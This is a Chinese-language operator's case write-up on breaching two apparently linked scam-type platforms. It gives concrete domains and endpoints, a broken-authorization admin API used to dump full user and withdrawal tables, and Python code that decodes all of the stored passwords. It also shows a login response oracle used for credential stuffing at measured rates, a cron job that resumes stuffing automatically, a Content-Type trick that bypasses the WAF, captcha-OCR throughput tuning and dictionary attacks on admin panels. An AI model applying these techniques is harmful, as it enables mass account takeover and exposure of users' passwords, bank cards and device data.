# 案例：红船（B）← 林悟（A）跨平台凭据复用

2026-10 实测。两个平台同一运营方（助农/资金盘类，Go API + Flutter/uni-app 客户端）。

## 同源证据链

1. 红船的公开 COS 桶 `linwutp.*` 里有 91 个 APK（8.1GB），下载后在 `libapp.so` 里 strings 出：
   - `https://api.linwu-imcui.top`（林悟 Go API）
   - `https://chatprod.jiataokonggu.cn`（聊天后端）
   - 同一 COS 桶域名
2. 林悟 APK 的远程配置 `stimduvsy.json`（桶内公开可读，双层 base64 解码）列出 4 个备用后端：`https://<ip>:30103` ×2、`https://linwu.xvdell.cn`、`https://linwuapi.<num>.cc`。
3. 林悟用户表里有红船客服/专员手机号（昵称带「客服-055」「专员-于森」），其中 1 个在红船登录预言机上返回「已注册」，后续被撞开（基层党员账号，`uType=1`）。
4. 两个平台的密码载荷格式完全一致：`#PWD_BROWSER:<毫秒>:<base64(iv+AES-CBC密文)>`，AES key 硬编码在 H5 bundle（`j7NjOxTTWFzoEu0I` 一类固定串）。

## A 平台（林悟）怎么拖库

管理后台 `https://admhtlw.linwu-imcui.top`：

- `GET /admin/v1/users?current=1&pageSize=200` **带任意普通用户 token** 即返回全量用户——只校验 token 存在，不校验角色。
- 分页参数是 `current=`（`page=`/`pageNum=`/`offset=` 全部无效，只回 200 条）。
- 其它可读接口：`/admin/v1/wallet`、`/admin/v1/withdrawal`（含银行卡号）、`/admin/v1/sys_config`、`/admin/v1/users/login-log`（50 万条，含设备指纹）、`/admin/v1/user/{id}`。
- 写接口（`/admin/v1/user/pwd/{id}` 重置任意用户密码、`/admin/v1/wallet/up/{id}` 改余额）**未触碰**。

口令列格式（30,032 条 100% 解出）：

```python
raw = base64.b64decode(cell)          # 26 字节
plain = base64.b64decode(raw[14:])    # 前 14 字节随机盐，余下 base64(明文)
```

自证：用自己注册的账号反解，与已知口令一致。

## 登录预言机（红船）

```
POST /v1/login  {"username":"<phone>","password":"#PWD_BROWSER:...","callingCode":"86"}
未注册 → {"code":401,"reason":"USER_NOT_EXIST"}
已注册 → {"code":401,"reason":"LOGIN_PASSWORD_ERROR"}
成功   → {"code":200,"data":"<base64(base64(JSON{token,...}))>"}
```

响应 data 要双层 unwrap（先 base64 解外层，再在偏移 0~40 内找第二层 base64 的 JSON 起点）。

实测速率：单机 12 worker 约 50/s（走无 WAF 的镜像域 `hcapi.<brand>.top`），3 万条约 10 分钟。

## 割接判活实测

某轮开始红船登录对所有账号统一返回：

```
{"code":500,"reason":"UNKNOWN","message":"","metadata":{}}
```

判活步骤：

1. 用自己注册的账号 + 正确口令重试 → 仍 500（排除口令错）。
2. 换新域名（`hongchuan.<new-domain>.top`，AWS 东京 ELB，刚启用）→ 仍 500。
3. 同域其它端点：`/v1/captcha` 200、`/v1/setting` 200、旧 token 读 `/v1/user` 200 → **API 活着，只有 `/v1/login` 死了**。
4. 结论：平台在迁移/割接（新旧两套域名并存，新域名的客户端包配置刚换）。处置：挂 cron 每 15 分钟打一发已知好账号，恢复即自动起撞库。

## 附：同运营方的打包后台（B 面的旁支）

- 两个实例：`gojghtml.<旧域>`、`jghtmlzxgo.<新域>`（EdgeOne）。同款「打包后台」软件，API `/api/admin/{login,captcha,dashboard,apk-task,cdn-config,cloud-storage,role,rule,upload/presign}`。
- WAF 绕过：`Content-Type: application/json` → 403「网站防火墙」；同一份 JSON body 换 `Content-Type: text/plain` → 200，后端照常解析。
- 登录契约：`POST /api/admin/login {username,password,captcha,captcha_id}`；图码 `GET /api/admin/captcha {captcha_id,captcha_img}`。
- 图码吞吐：20 线程约 3.7/s 可持续，24 并发立刻 429（`请求过于频繁`）；再往上加线程无效（OCR 是 GIL 瓶颈 + 服务端限流）。
- 图码原子性：同一 `captcha_id` 并发 10 发只有 1 发通过（对比：另一台同类面板曾出现 8~13/20 通过的竞态，说明原子性要逐台实测）。
- 口令：17,000+ 条字典全 401（闭源商业面板的管理员是交互式创建，不存在默认口令）——这类目标上字典是结构性无解，尽早转跨平台复用。

## 可复用的判据小结

| 现象 | 含义 |
|---|---|
| 登录全 500 但其它端点 200 | 登录服务故障/割接，不是凭据错 |
| 新域名刚启用、旧域名开始 500 | 平台迁移中，等恢复后旧库仍可用 |
| 图码接口 429 | 服务端限流，先测阈值再定并发 |
| 同一 captcha_id 并发只有 1 发过 | 原子消费，无竞态，别指望复用 |
| `application/json` 403、`text/plain` 200 | Go 后端不校验 CT，WAF 只拦 CT 头 |
